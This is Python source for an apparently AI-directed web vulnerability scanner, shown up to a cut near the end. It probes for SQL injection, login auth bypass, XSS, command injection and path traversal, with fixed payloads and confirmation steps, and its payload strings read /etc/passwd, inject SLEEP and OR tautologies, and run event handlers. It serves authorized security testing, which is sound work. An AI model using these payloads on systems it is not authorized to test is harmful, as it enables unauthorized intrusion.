"""Active, non-destructive vulnerability probes with built-in verification.

Every probe:
  * runs through an already-authorized WebSession (scope + denylist enforced),
  * uses fixed, harmless payloads chosen here -- the model chooses *where* to
    probe (path / parameter / method / technique), never the payload,
  * performs a detection step and then an independent confirmation step,
  * returns one verdict:
        verified             signal observed AND independently confirmed
        detected_unverified  signal observed, confirmation did not succeed
        false_positive       signal observed, but a control request shows the
                             same signal, so it is not caused by the input
        not_vulnerable       no signal for the tested technique/context
        inconclusive         could not decide (errors, timeouts, not logged in)
  * writes full request/response evidence (cookies redacted) to EVIDENCE_DIR.

Payloads never modify or delete data: SQL probes are read-only predicates and
SLEEP(); command probes run `echo` arithmetic or `sleep`; file probes read
/etc/passwd; redirect probes only read the Location header (never followed);
XSS probes set document.title in a sandboxed headless browser.
"""
from __future__ import annotations

import html
import itertools
import json
import os
import re
import secrets
import threading
import time
from pathlib import Path
from urllib.parse import parse_qs, quote, urlencode, urljoin, urlparse

import httpx
from bs4 import BeautifulSoup

from web_session import WebSession, check_params_allowed, check_submission_safe, redact_headers, redact_text, BlockedRequest, throttle

VERDICTS = ("verified", "detected_unverified", "false_positive", "not_vulnerable", "inconclusive")
_evidence_lock = threading.Lock()
_evidence_counter = itertools.count(1)

SQL_ERRORS = re.compile(
    r"(You have an error in your SQL syntax|mysqli?_[a-z_]+\(|mysqli_sql_exception|"
    r"Warning: mysql|SQLSTATE\[|Unclosed quotation mark|quoted string not properly terminated|"
    r"unterminated quoted string|pg_query\(|PostgreSQL.*ERROR|SQLite3?::|sqlite3\.OperationalError|"
    r"ORA-\d{5}|Microsoft OLE DB Provider for SQL Server|syntax error at or near|"
    r"MariaDB server version for the right syntax|SQLITE_ERROR|SequelizeDatabaseError|"
    r"unrecognized token|near \"[^\"]{0,30}\": syntax error)", re.I)
PASSWD_RE = re.compile(r"root:[^:\n<]*:0:0:")
WININI_RE = re.compile(r"\[fonts\]|for 16-bit app support", re.I)
B64_ROOT = "cm9vdDp4OjA6MDo"  # base64("root:x:0:0:")


class Probe:
    def __init__(self, tool, technique, sess: WebSession, path, method, parameter, params,
                 body_format="form"):
        if body_format not in ("form", "json"):
            raise BlockedRequest("body_format must be form or json")
        self.body_format = body_format
        if method not in ("GET", "POST"):
            raise BlockedRequest("method must be GET or POST")
        if not isinstance(parameter, str) or not parameter or len(parameter) > 100:
            raise BlockedRequest("parameter must be a non-empty name")
        self.tool, self.technique = tool, technique
        self.method = method
        self.parameter = parameter
        # A query string in `path` is merged into params so the tested parameter is
        # never duplicated (a duplicate could shadow the payload -> false negative).
        base_path, _, query = path.partition("?")
        merged = {k: v[0] for k, v in parse_qs(query, keep_blank_values=True).items()}
        merged.update(params or {})
        self.sess, self.path = sess, base_path or "/"
        # SPA fragment routes ("/#/search"): the server only ever sees the part before '#'.
        self.server_path = self.path.split("#", 1)[0] or "/"
        self.params = check_params_allowed(merged)
        check_submission_safe(self.params, parameter)
        check_params_allowed({parameter: ""})
        self.attempts: list[dict] = []
        self.relogins = 0
        self.observed: list[str] = []
        # REST path parameters: '/users/v1/{username}' - the value goes into the path
        self.path_params = re.findall(r"\{([A-Za-z0-9_.-]+)\}", self.server_path)

    def default_value(self, fallback):
        return self.params.get(self.parameter) or fallback

    def _fill_path(self, fields):
        path = self.server_path
        for name in self.path_params:
            v = fields.pop(name, None)
            path = path.replace("{" + name + "}", quote(str(v if v not in (None, "") else "1"), safe=""))
        return path

    def send(self, value, label, keep_body=True, extra_headers=None, inject=True):
        fields = dict(self.params)
        if inject:
            fields[self.parameter] = value
        elif self.parameter not in self.path_params:
            fields.pop(self.parameter, None)
        path = self._fill_path(fields)
        if self.method == "GET":
            resp, elapsed, relogin = self.sess.request("GET", path, params=fields or None,
                                                       extra_headers=extra_headers)
        elif self.body_format == "json":
            resp, elapsed, relogin = self.sess.request("POST", path, json_body=fields,
                                                       extra_headers=extra_headers)
        else:
            resp, elapsed, relogin = self.sess.request("POST", path, data=fields,
                                                       extra_headers=extra_headers)
        self.relogins += int(relogin)
        body = resp.text[:256 * 1024]
        req = resp.request
        self.attempts.append({
            "label": label,
            "payload": value,
            "request": {
                "method": req.method,
                "target": req.url.raw_path.decode("ascii", "replace"),
                "headers": redact_headers(dict(req.headers)),
                "body": redact_text((req.content or b"").decode("utf-8", "replace")[:4000]),
            },
            "response": {
                "status": resp.status_code,
                "headers": redact_headers(dict(resp.headers)),
                "elapsed_s": round(elapsed, 3),
                "length": len(resp.content or b""),
                "body": redact_text(body[:30000]) if keep_body else "",
            },
            "relogin": relogin,
        })
        return resp, body, elapsed

    def url_for(self, value, browser_literal=False):
        """GET URL for a payload. browser_literal=True keeps URI-reserved characters
        (= / ; : , ? @ ( ) ' ! *) unencoded, the way a crafted link reaches a browser;
        client-side sinks using decodeURI() never decode %3D, %2F ... (DOM XSS)."""
        fields = dict(self.params)
        fields[self.parameter] = value
        if self.path_params:
            path = self._fill_path(fields)
            return self.sess.public_base + path + ("?" + urlencode(fields) if fields else "")
        sep = "&" if "?" in self.path else "?"
        if "#" in self.path:  # fragment route: the query lives inside the fragment
            browser_literal = True
        if browser_literal:
            others = urlencode({k: v for k, v in fields.items() if k != self.parameter})
            return (self.sess.public_base + self.path + sep + (others + "&" if others else "")
                    + quote(self.parameter, safe="") + "=" + quote(value, safe="/=:;,?@!*()'"))
        return self.sess.public_base + self.path + sep + urlencode(fields)

    def proof(self, requests, checks, browser=None):
        """Declarative proof of a VERIFIED result: the exact requests that demonstrated
        the behaviour and the assertions they satisfied. poc.py turns it into a
        standalone reproduction script. requests: [(id, value, label, normalize_to)]."""
        reqs = []
        for rid, value, label, norm, *more in requests:
            orig = next((a for a in reversed(self.attempts) if a["payload"] == value), None)
            reqs.append({"id": rid, "value": value, "label": label, "normalize_to": norm,
                         **(more[0] if more else {}),
                         "original": ({"status": orig["response"]["status"],
                                       "length": orig["response"]["length"],
                                       "elapsed_s": orig["response"]["elapsed_s"],
                                       "request_target": orig["request"]["target"]} if orig else None)})
        return {
            "base_url": self.sess.public_base, "path": self.path, "server_path": self.server_path,
            "method": self.method, "body_format": self.body_format, "parameter": self.parameter,
            "params": {k: v for k, v in self.params.items() if k != self.parameter},
            "path_defaults": {k: self.params.get(k, "1") for k in self.path_params},
            "requests": reqs, "checks": checks, "browser": browser,
            "session": {"authenticated": bool(self.sess.authenticated),
                        "cookie_names": sorted(self.sess.cookies),
                        "bearer": bool(getattr(self.sess, "bearer", None))},
        }

    def result(self, verdict, reason, signal_excerpt="", confirmation="", extra=None):
        assert verdict in VERDICTS
        evidence_file = _write_evidence(self, verdict, reason)
        summary = [{
            "label": a["label"], "payload": a["payload"][:160],
            "status": a["response"]["status"], "length": a["response"]["length"],
            "elapsed_s": a["response"]["elapsed_s"],
            "location": a["response"]["headers"].get("location", "")[:200],
        } for a in self.attempts]
        out = {
            "tool": self.tool, "technique": self.technique, "path": self.path,
            "method": self.method, "parameter": self.parameter,
            "verdict": verdict, "reason": reason, "confirmation": confirmation,
            "signal_excerpt": redact_text(signal_excerpt[:600]), "attempts": summary,
            "requests_sent": len(self.attempts), "session_relogins": self.relogins,
            "evidence_file": evidence_file,
        }
        if extra:
            out.update(extra)
        return out


def _write_evidence(probe: Probe, verdict, reason):
    folder = os.environ.get("EVIDENCE_DIR", "").strip()
    if not folder:
        return None
    path = Path(folder)
    path.mkdir(parents=True, exist_ok=True)
    with _evidence_lock:
        n = next(_evidence_counter)
    name = f"probe-{n:03d}-{probe.tool}-{re.sub(r'[^a-z0-9]+', '_', probe.technique)}.json"
    (path / name).write_text(json.dumps({
        "tool": probe.tool, "technique": probe.technique, "base_url": probe.sess.public_base,
        "path": probe.path, "method": probe.method, "parameter": probe.parameter,
        "verdict": verdict, "reason": reason, "attempts": probe.attempts,
        "recorded_at": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
    }, indent=2, ensure_ascii=False))
    return str(path / name)


def _excerpt(body, needle, width=150):
    i = body.find(needle)
    if i < 0:
        return ""
    return body[max(0, i - width): i + len(needle) + width]


def _normalize(body, payload=None, base_value=None):
    text = body
    if payload is not None and base_value is not None:
        for variant in {payload, html.escape(payload), html.escape(payload, quote=False),
                        urlencode({"x": payload})[2:]}:
            text = text.replace(variant, base_value)
    # dynamic anti-CSRF tokens / nonces would make identical pages differ
    text = re.sub(r"(value|content|nonce)=(['\"])[A-Za-z0-9+/=_-]{16,}\2", r"\1=\2TOKEN\2", text)
    return text


def _logged_out(probe, resp):
    return probe.sess.looks_logged_out(resp)


# ---------------------------------------------------------------------------
# SQL injection
# ---------------------------------------------------------------------------
def sqli_probe(probe: Probe):
    if probe.technique == "auth_bypass":
        return _auth_bypass(probe)  # before any baseline: never submit a real password
    v = probe.default_value("1")
    base, base_body, base_t = probe.send(v, "baseline")
    if _logged_out(probe, base):
        return probe.result("inconclusive", "baseline request redirected to login; session not authenticated")

    if probe.technique == "error_based":
        if SQL_ERRORS.search(base_body):
            return probe.result("inconclusive", "baseline response already contains a database error")
        anomalies = []
        for quote in ("'", '"'):
            r, body, _ = probe.send(v + quote, f"unbalanced {quote}")
            m = SQL_ERRORS.search(body)
            if not m and r.status_code >= 500 and base.status_code < 500:
                # Errors hidden (display_errors=off / exception -> HTTP 500). Confirm that the
                # failure depends only on quote balance using two different valid syntaxes.
                ok = []
                for ctrl, label in ((v + quote * 2, "balanced doubled quote"),
                                    (f"{v}{quote} AND {quote}1{quote}={quote}1", "balanced AND predicate")):
                    rc, _, _ = probe.send(ctrl, f"control: {label}")
                    ok.append(rc.status_code < 500)
                detail = (f"unbalanced {quote} -> HTTP {r.status_code} (baseline HTTP {base.status_code}); "
                          f"balanced controls -> {'no server error' if all(ok) else 'mixed'}")
                if all(ok):
                    return probe.result("verified", "server error appears only when a quote is unbalanced and "
                                        "disappears with two different balanced SQL syntaxes (error-based, errors hidden): " + detail,
                                        f"HTTP {r.status_code} on {v + quote!r}",
                                        confirmation="balanced doubled quote and balanced AND-predicate both return normally",
                                        extra={"context": "string", "dbms_error": None, "hidden_errors": True,
                                               "proof": probe.proof(
                                                   [("unbalanced", v + quote, "unbalanced quote", None),
                                                    ("balanced_doubled", v + quote * 2, "balanced doubled quote", None),
                                                    ("balanced_and", f"{v}{quote} AND {quote}1{quote}={quote}1", "balanced AND predicate", None)],
                                                   [{"type": "status", "req": "unbalanced", "op": ">=", "value": 500},
                                                    {"type": "status", "req": "balanced_doubled", "op": "<", "value": 500},
                                                    {"type": "status", "req": "balanced_and", "op": "<", "value": 500}])})
                if any(ok):
                    return probe.result("detected_unverified", detail)
                anomalies.append(detail)
                continue
            if not m:
                continue
            _, ctrl_body, _ = probe.send(v + quote * 2, f"balanced {quote}{quote} control")
            if SQL_ERRORS.search(ctrl_body):
                return probe.result(
                    "false_positive" if SQL_ERRORS.search(ctrl_body).group(0) == m.group(0) else "detected_unverified",
                    "database error appears for both unbalanced and balanced quotes; not caused by quote injection",
                    _excerpt(body, m.group(0)))
            return probe.result(
                "verified",
                f"unbalanced {quote} triggers a database error that disappears when the quote is balanced",
                _excerpt(body, m.group(0)),
                confirmation=f"control {v + quote * 2!r} returned no database error",
                extra={"context": "string" if quote else "numeric", "dbms_error": m.group(0),
                       "proof": probe.proof(
                           [("unbalanced", v + quote, "unbalanced quote", None),
                            ("balanced", v + quote * 2, "balanced quote control", None)],
                           [{"type": "regex", "req": "unbalanced", "pattern": "SQL_ERRORS", "expect": True},
                            {"type": "regex", "req": "balanced", "pattern": "SQL_ERRORS", "expect": False}])})
        if anomalies:
            return probe.result("inconclusive", "server errors not tied to quote balance: " + "; ".join(anomalies))
        return probe.result("not_vulnerable", "no database error triggered by unbalanced quotes "
                            "(error-based only; boolean_based/time_based may still apply)")

    if probe.technique == "boolean_based":
        base2, base2_body, _ = probe.send(v, "baseline repeat")
        stable = _normalize(base_body) == _normalize(base2_body)
        contexts = [
            ("string_single", lambda a, b: f"{v}' AND '{a}'='{b}"),
            ("numeric", lambda a, b: f"{v} AND {a}={b}"),
            ("string_double", lambda a, b: f'{v}" AND "{a}"="{b}'),
        ]

        def differential(make, a, b, tag):
            t_payload, f_payload = make(a, a), make(a, b)
            rt, bt, _ = probe.send(t_payload, f"{tag} TRUE {a}={a}")
            rf, bf, _ = probe.send(f_payload, f"{tag} FALSE {a}={b}")
            nb = _normalize(base_body)
            nt = _normalize(bt, t_payload, v)
            nf = _normalize(bf, f_payload, v)
            if stable:
                true_like = nt == nb and rt.status_code == base.status_code
                false_differs = nf != nb or rf.status_code != base.status_code
            else:
                from difflib import SequenceMatcher
                st = SequenceMatcher(None, nb, nt).ratio()
                sf = SequenceMatcher(None, nb, nf).ratio()
                true_like = st > 0.98
                false_differs = sf < st - 0.02 or rf.status_code != rt.status_code
            return true_like and false_differs, rt, rf

        def terminated(prefix, closer, comment, a, b, tag):
            """TRUE/FALSE predicates compared with a comment-only control (independent of
            the baseline, works inside LIKE '%..%' and parenthesised WHERE clauses)."""
            ctrl = f"{prefix}'{closer}{comment}"
            t_payload = f"{prefix}'{closer} AND {a}={a}{comment}"
            f_payload = f"{prefix}'{closer} AND {a}={b}{comment}"
            rc, bc, _ = probe.send(ctrl, f"{tag} control (comment only)")
            if rc.status_code >= 500 or SQL_ERRORS.search(bc):
                return False, None, None
            rt, bt, _ = probe.send(t_payload, f"{tag} TRUE {a}={a}")
            rf, bf, _ = probe.send(f_payload, f"{tag} FALSE {a}={b}")
            nc, nt, nf = _normalize(bc, ctrl, "X"), _normalize(bt, t_payload, "X"), _normalize(bf, f_payload, "X")
            return (nt == nc and rt.status_code == rc.status_code and
                    (nf != nc or rf.status_code != rc.status_code)), rt, rf

        for name, make in contexts:
            hit, rt, rf = differential(make, 7, 8, name)
            if not hit:
                continue
            a = secrets.randbelow(80) + 11
            again, _, _ = differential(make, a, a + 1, name + " confirm")
            detail = (f"TRUE predicate matches baseline (HTTP {rt.status_code}); FALSE predicate "
                      f"changes the response (HTTP {rf.status_code}, {len(rf.content)} vs "
                      f"{len(base.content)} bytes)")
            if again:
                return probe.result("verified", f"boolean-based ({name} context): " + detail,
                                    confirmation=f"repeated with fresh operands {a}={a} / {a}={a + 1}",
                                    extra={"context": name, "baseline_stable": stable,
                                           "proof": probe.proof(
                                               [("baseline", v, "baseline", None),
                                                ("true", make(7, 7), "TRUE predicate", v),
                                                ("false", make(7, 8), "FALSE predicate", v)],
                                               [{"type": "boolean", "ref": "baseline", "true": "true", "false": "false",
                                                 "mode": "exact" if stable else "ratio"}])})
            return probe.result("detected_unverified", f"boolean differential seen once ({name}) but not reproduced",
                                extra={"context": name, "baseline_stable": stable})
        for prefix in dict.fromkeys([v, ""]):
            for closer in ("", ")", "))"):
                for comment in ("-- -", "--"):
                    tag = f"terminated prefix={prefix!r} closer={closer!r} comment={comment!r}"
                    hit, rt, rf = terminated(prefix, closer, comment, 7, 8, tag)
                    if not hit:
                        continue
                    a = secrets.randbelow(80) + 11
                    again, _, _ = terminated(prefix, closer, comment, a, a + 1, tag + " confirm")
                    detail = (f"statement-terminated predicate ({prefix!r}'{closer} ... {comment}): TRUE matches the "
                              f"comment-only control, FALSE changes the response (HTTP {rf.status_code}, "
                              f"{len(rf.content)} vs {len(rt.content)} bytes)")
                    if again:
                        return probe.result("verified", detail,
                                            confirmation=f"repeated with fresh operands {a}={a} / {a}={a + 1}",
                                            extra={"context": f"terminated{closer}", "baseline_stable": stable,
                                                   "proof": probe.proof(
                                                       [("control", f"{prefix}'{closer}{comment}", "comment-only control", "X"),
                                                        ("true", f"{prefix}'{closer} AND 7=7{comment}", "TRUE predicate", "X"),
                                                        ("false", f"{prefix}'{closer} AND 7=8{comment}", "FALSE predicate", "X")],
                                                       [{"type": "boolean", "ref": "control", "true": "true",
                                                         "false": "false", "mode": "exact"}])})
                    return probe.result("detected_unverified", detail + " (not reproduced)")
        return probe.result("not_vulnerable",
                            "TRUE/FALSE predicates did not produce a consistent response differential",
                            extra={"baseline_stable": stable})

    if probe.technique == "time_based":
        _, _, t2 = probe.send(v, "baseline timing repeat")
        tb = max(base_t, t2)
        delay = 4
        contexts = [
            ("string_single", lambda d: f"{v}' AND SLEEP({d}) AND '1'='1"),
            ("numeric", lambda d: f"{v} AND SLEEP({d})"),
        ]
        for name, make in contexts:
            try:
                _, _, t_slow = probe.send(make(delay), f"{name} SLEEP({delay})")
            except httpx.TimeoutException:
                return probe.result("inconclusive", "request timed out during time-based probe")
            if t_slow < tb + delay - 0.6:
                continue
            _, _, t_zero = probe.send(make(0), f"{name} SLEEP(0) control")
            _, _, t_slow2 = probe.send(make(delay), f"{name} SLEEP({delay}) repeat")
            detail = f"baseline {tb:.2f}s, SLEEP({delay}) {t_slow:.2f}s/{t_slow2:.2f}s, SLEEP(0) {t_zero:.2f}s"
            if t_zero < tb + 1.5 and t_slow2 >= tb + delay - 0.6:
                return probe.result("verified", f"time-based ({name} context, MySQL SLEEP): {detail}",
                                    confirmation="delay tracks the injected SLEEP argument",
                                    extra={"context": name, "proof": probe.proof(
                                        [("sleep0", make(0), "SLEEP(0) control", None),
                                         ("sleep", make(delay), f"SLEEP({delay})", None)],
                                        [{"type": "timing", "slow": "sleep", "fast": "sleep0", "min_diff": delay - 0.6}])})
            if t_zero >= tb + delay - 0.6:
                return probe.result("false_positive", f"slow responses are not caused by SLEEP: {detail}")
            return probe.result("detected_unverified", f"delay observed once but not reproduced: {detail}")
        return probe.result("not_vulnerable", f"no SLEEP-induced delay (baseline {tb:.2f}s)")

    raise BlockedRequest("technique must be error_based, boolean_based, time_based or auth_bypass")


AUTH_USER_RE = re.compile(r"user|login|email|mail|name|account|uid", re.I)


def _auth_bypass(probe: Probe):
    """Login-form SQL injection: OR-tautology vs OR-contradiction in the username field.
    Only allowed on authentication forms (a password field is present): login checks are
    SELECT statements, so OR predicates cannot modify data."""
    pw_fields = [k for k in probe.params if re.search(r"pass|pwd", k, re.I)]
    if not pw_fields or probe.parameter in pw_fields or not AUTH_USER_RE.search(probe.parameter):
        raise BlockedRequest("auth_bypass is only allowed on the username/email field of a login form "
                             "that also has a password field (pass it in params)")
    for k in pw_fields:  # never submit a real password
        probe.params[k] = "vxpw" + secrets.token_hex(3)
    user = "vx" + secrets.token_hex(3)
    _, fail_body, _ = probe.send(user, "failed-login baseline (random user)")
    fail = probe.attempts[-1]["response"]["status"]
    # " LIMIT 1": many logins require exactly one matching row (e.g. num_rows == 1)
    for limit, comment in [(lim, c) for lim in ("", " LIMIT 1") for c in ("-- -", "#", "--")]:
        t_payload = f"{user}' OR '7'='7'{limit}{comment}"
        f_payload = f"{user}' OR '7'='8'{limit}{comment}"
        rt, bt, _ = probe.send(t_payload, f"OR tautology {comment!r}")
        rf, bf, _ = probe.send(f_payload, f"OR contradiction {comment!r}")
        if SQL_ERRORS.search(bt) or rt.status_code >= 500:
            continue
        nb = _normalize(fail_body, user, "X")
        nt, nf = _normalize(bt, t_payload, "X"), _normalize(bf, f_payload, "X")
        if not (nf == nb and rf.status_code == fail and (nt != nb or rt.status_code != fail)):
            continue
        u2 = "vx" + secrets.token_hex(3)
        t2, f2 = f"{u2}' OR '3'='3'{limit}{comment}", f"{u2}' OR '3'='4'{limit}{comment}"
        rt2, bt2, _ = probe.send(t2, "confirm tautology (fresh)")
        rf2, bf2, _ = probe.send(f2, "confirm contradiction (fresh)")
        if (rt2.status_code, _normalize(bt2, t2, "X")) != (rf2.status_code, _normalize(bf2, f2, "X")):
            return probe.result(
                "verified",
                f"login result changes only when an OR tautology is injected into '{probe.parameter}' "
                f"(failed login HTTP {fail}; tautology HTTP {rt.status_code}, {len(rt.content)} bytes; "
                f"contradiction identical to failed login)",
                confirmation=f"reproduced with a fresh random username and different operands (suffix {limit + comment!r})",
                extra={"context": "auth", "suffix": limit + comment, "proof": probe.proof(
                    [("failed", user, "failed login (random user, random password)", "X"),
                     ("tautology", t_payload, "OR tautology", "X"),
                     ("contradiction", f_payload, "OR contradiction", "X")],
                    [{"type": "compare", "a": "contradiction", "b": "failed", "expect": "same"},
                     {"type": "compare", "a": "tautology", "b": "failed", "expect": "differs"}])})
        return probe.result("detected_unverified", "OR tautology changed the login result once but not on repeat")
    return probe.result("not_vulnerable", "OR tautology/contradiction did not change the login outcome")


# ---------------------------------------------------------------------------
# Cross-site scripting
# ---------------------------------------------------------------------------
XSS_BREAKOUTS = ["", "\">", "'>", "</textarea>", "</option></select>"]


def _browser_title_check(probe: Probe, url: str, expect: str) -> dict:
    """Load a GET URL in headless Chromium (same-origin only) and read document.title."""
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        return {"browser_checked": False, "reason": "playwright not installed"}
    base = urlparse(probe.sess.public_base)
    origin = (base.scheme, base.hostname, base.port or (443 if base.scheme == "https" else 80))
    try:
        with sync_playwright() as p:
            pin = []  # keep browser traffic on the IP the scope gate approved
            if probe.sess.dest.get("hostname"):
                pin = [f"--host-resolver-rules=MAP {probe.sess.dest['hostname']} {probe.sess.dest['ip']},EXCLUDE localhost"]
            browser = p.chromium.launch(headless=True, args=pin)
            ctx = browser.new_context(ignore_https_errors=True, service_workers="block")
            if probe.sess.cookies:
                ctx.add_cookies([{"name": k, "value": v, "url": probe.sess.public_base + "/"}
                                 for k, v in probe.sess.cookies.items()])
            page = ctx.new_page()

            def guard(route):
                if route.request.method not in ("GET", "HEAD"):
                    return route.abort()  # page JS must not write data during verification
                u = urlparse(route.request.url)
                o = (u.scheme, u.hostname, u.port or (443 if u.scheme == "https" else 80))
                if o != origin:
                    return route.abort()
                throttle()
                return route.continue_()

            page.route("**/*", guard)
            page.on("dialog", lambda d: d.dismiss())
            page.goto(url, wait_until="load", timeout=15000)
            try:
                page.wait_for_load_state("networkidle", timeout=5000)
            except Exception:
                pass
            page.wait_for_timeout(700)
            title = page.title()
            marker = page.evaluate("() => document.documentElement.dataset.vx || ''")
            ctx.close()
            browser.close()
        return {"browser_checked": True, "executed": expect in (title, marker),
                "observed_title": title[:120], "observed_marker": marker[:40]}
    except Exception as exc:  # browser problems must not crash the probe
        return {"browser_checked": False, "reason": f"{type(exc).__name__}: {str(exc)[:200]}"}


def xss_probe(probe: Probe):
    v = probe.default_value("test")
    if probe.technique == "dom":
        if probe.method != "GET":
            raise BlockedRequest("dom technique requires method GET")
        base, _, _ = probe.send(v, "baseline")
        if _logged_out(probe, base):
            return probe.result("inconclusive", "baseline redirected to login; session not authenticated")
        for prefix, literal in [(p, lit) for p in XSS_BREAKOUTS for lit in (True, False)]:
            m = "vx" + secrets.token_hex(4)
            payload = f"{prefix}<img src=x onerror=document.documentElement.dataset.vx='{m}'>"
            url = probe.url_for(payload, browser_literal=literal)
            check = _browser_title_check(probe, url, m)
            probe.attempts.append({"label": f"browser DOM check prefix={prefix!r} "
                                            f"{'literal-reserved' if literal else 'form-encoded'} URL",
                                   "payload": payload,
                                   "request": {"method": "GET (browser)", "target": url[len(probe.sess.public_base):],
                                               "headers": {}, "body": ""},
                                   "response": {"status": None, "headers": {}, "elapsed_s": 0, "length": 0,
                                                "body": json.dumps(check)}, "relogin": False})
            if not check.get("browser_checked"):
                return probe.result("inconclusive", f"browser verification unavailable: {check.get('reason')}")
            if check.get("executed"):
                _, raw_body, _ = probe.send(payload, "server response check (is the sink server-side?)")
                server_side = f"dataset.vx='{m}'" in raw_body
                return probe.result("verified", f"injected event handler executed in headless Chromium (page marker set) via {url[len(probe.sess.public_base):][:200]}"
                                    + ("; payload is reflected by the server, so the sink is server-side (reflected XSS)" if server_side
                                       else "; payload absent from server HTML, so the sink is client-side (DOM XSS)"),
                                    confirmation=f"injected handler set a page marker == {m!r}",
                                    extra={"executed_in_browser": True, "breakout": prefix, "server_side_reflection": server_side,
                                           "proof": probe.proof([], [{"type": "browser_marker"}],
                                                                browser={"url": url[len(probe.sess.public_base):], "marker": m})})
        return probe.result("not_vulnerable", "no payload executed in the browser for this parameter")

    if probe.technique != "reflected":
        raise BlockedRequest("technique must be reflected or dom")

    marker = "vx" + secrets.token_hex(4)
    r0, b0, _ = probe.send(marker, "reflection marker")
    if _logged_out(probe, r0):
        return probe.result("inconclusive", "request redirected to login; session not authenticated")
    if marker not in b0:
        return probe.result("not_vulnerable", "harmless marker was not reflected in the response")

    tag = f"<{marker}x>"
    r1, b1, _ = probe.send(tag, "raw tag injection")
    if tag not in b1:
        enc = html.escape(tag) in b1
        return probe.result("not_vulnerable",
                            "marker reflected but angle brackets are " + ("HTML-encoded" if enc else "filtered"),
                            _excerpt(b1, marker))

    # Confirmation: an element with an event handler must survive as a real DOM element.
    for prefix in XSS_BREAKOUTS:
        m2 = "vx" + secrets.token_hex(4)
        payload = f"{prefix}<img src=x id={m2} onerror=document.documentElement.dataset.vx='{m2}'>"
        r2, b2, _ = probe.send(payload, f"event-handler element prefix={prefix!r}")
        soup = BeautifulSoup(b2, "html.parser")
        el = soup.find("img", id=m2)
        if el is None or not el.get("onerror"):
            continue
        extra = {"breakout": prefix, "dom_element_parsed": True}
        confirmation = "an <img> element with an onerror handler is present in the parsed response DOM"
        checks = [{"type": "element", "req": "payload", "tag": "img", "id": m2, "attr": "onerror"}]
        browser = None
        if probe.method == "GET":
            check = _browser_title_check(probe, probe.url_for(payload), m2)
            extra.update(check)
            if check.get("executed"):
                confirmation += "; handler executed in headless Chromium (page marker set)"
                browser = {"url": probe.url_for(payload)[len(probe.sess.public_base):], "marker": m2}
                checks.append({"type": "browser_marker"})
        extra["proof"] = probe.proof([("payload", payload, "event-handler element", None)], checks, browser)
        return probe.result("verified", "user input is reflected into HTML without encoding; injected element with event handler parsed",
                            _excerpt(b2, f"id={m2}"), confirmation=confirmation, extra=extra)
    return probe.result("detected_unverified",
                        "raw tag reflected, but no event-handler element survived (possible filtering)",
                        _excerpt(b1, tag))


# ---------------------------------------------------------------------------
# OS command injection
# ---------------------------------------------------------------------------
CMD_SEPARATORS = [";", "|", "&&", "\n"]


def cmdi_probe(probe: Probe):
    v = probe.default_value("127.0.0.1")
    base, base_body, base_t = probe.send(v, "baseline")
    if _logged_out(probe, base):
        return probe.result("inconclusive", "baseline redirected to login; session not authenticated")

    if probe.technique == "output_based":
        for sep in CMD_SEPARATORS:
            a, b = secrets.randbelow(900) + 100, secrets.randbelow(900) + 100
            expect = f"vx{a * b}"
            payload = f"{v}{sep}echo vx$(({a}*{b}))"
            _, body, _ = probe.send(payload, f"echo arithmetic sep={sep!r}")
            if expect not in body or expect in base_body:
                continue
            c, d = secrets.randbelow(900) + 100, secrets.randbelow(900) + 100
            expect2 = f"vx{c * d}"
            _, body2, _ = probe.send(f"{v}{sep}echo vx$(({c}*{d}))", f"confirm sep={sep!r}")
            if expect2 in body2:
                return probe.result("verified",
                                    f"shell evaluated injected arithmetic via separator {sep!r}: {a}*{b} -> {a * b}",
                                    _excerpt(body, expect),
                                    confirmation=f"second expression {c}*{d} -> {c * d} also evaluated",
                                    extra={"separator": sep, "proof": probe.proof(
                                        [("baseline", v, "baseline", None),
                                         ("payload", payload, "echo arithmetic", None)],
                                        [{"type": "contains", "req": "payload", "text": expect, "expect": True},
                                         {"type": "contains", "req": "baseline", "text": expect, "expect": False}])})
            return probe.result("detected_unverified", f"computed value seen once via {sep!r} but not reproduced",
                                _excerpt(body, expect))
        return probe.result("not_vulnerable", "no separator caused the shell to evaluate injected arithmetic")

    if probe.technique == "time_based":
        _, _, t2 = probe.send(v, "baseline timing repeat")
        tb = max(base_t, t2)
        for sep in CMD_SEPARATORS:
            try:
                _, _, ts = probe.send(f"{v}{sep}sleep 5", f"sleep 5 sep={sep!r}")
            except httpx.TimeoutException:
                return probe.result("inconclusive", "timeout during time-based probe")
            if ts < tb + 4.3:
                continue
            _, _, t0 = probe.send(f"{v}{sep}sleep 0", f"sleep 0 control sep={sep!r}")
            detail = f"baseline {tb:.2f}s, sleep 5 {ts:.2f}s, sleep 0 {t0:.2f}s"
            if t0 < tb + 1.5:
                return probe.result("verified", f"response delay tracks injected sleep via {sep!r}: {detail}",
                                    confirmation="sleep 0 control returned at baseline speed",
                                    extra={"separator": sep, "proof": probe.proof(
                                        [("sleep0", f"{v}{sep}sleep 0", "sleep 0 control", None),
                                         ("sleep", f"{v}{sep}sleep 5", "sleep 5", None)],
                                        [{"type": "timing", "slow": "sleep", "fast": "sleep0", "min_diff": 4.3}])})
            return probe.result("false_positive", f"delay not caused by injected sleep: {detail}")
        return probe.result("not_vulnerable", f"no injected sleep delay (baseline {tb:.2f}s)")

    raise BlockedRequest("technique must be output_based or time_based")


# ---------------------------------------------------------------------------
# Local file inclusion / path traversal
# ---------------------------------------------------------------------------
LFI_PAYLOADS = [
    "/etc/passwd",
    "../../../../../../../../etc/passwd",
    "....//....//....//....//....//....//....//....//etc/passwd",
    "file:///etc/passwd",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
]


def _file_signal(body):
    for rx in (PASSWD_RE, WININI_RE):
        m = rx.search(body)
        if m:
            return m.group(0)
    if B64_ROOT in body:
        return B64_ROOT
    return None


def lfi_probe(probe: Probe):
    if probe.technique != "path_traversal":
        raise BlockedRequest("technique must be path_traversal")
    v = probe.default_value("index.php")
    base, base_body, _ = probe.send(v, "baseline")
    if _logged_out(probe, base):
        return probe.result("inconclusive", "baseline redirected to login; session not authenticated")
    if _file_signal(base_body):
        return probe.result("inconclusive", "baseline already contains file-content signature")
    for payload in LFI_PAYLOADS:
        _, body, _ = probe.send(payload, "file read attempt")
        sig = _file_signal(body)
        if not sig:
            continue
        bogus = payload.replace("passwd", f"vx{secrets.token_hex(4)}_missing")
        _, cbody, _ = probe.send(bogus, "non-existent file control")
        if _file_signal(cbody):
            return probe.result("false_positive", "file signature also present for a non-existent file",
                                _excerpt(body, sig))
        return probe.result("verified", f"contents of a local system file were returned for payload {payload!r}",
                            _excerpt(body, sig, 200),
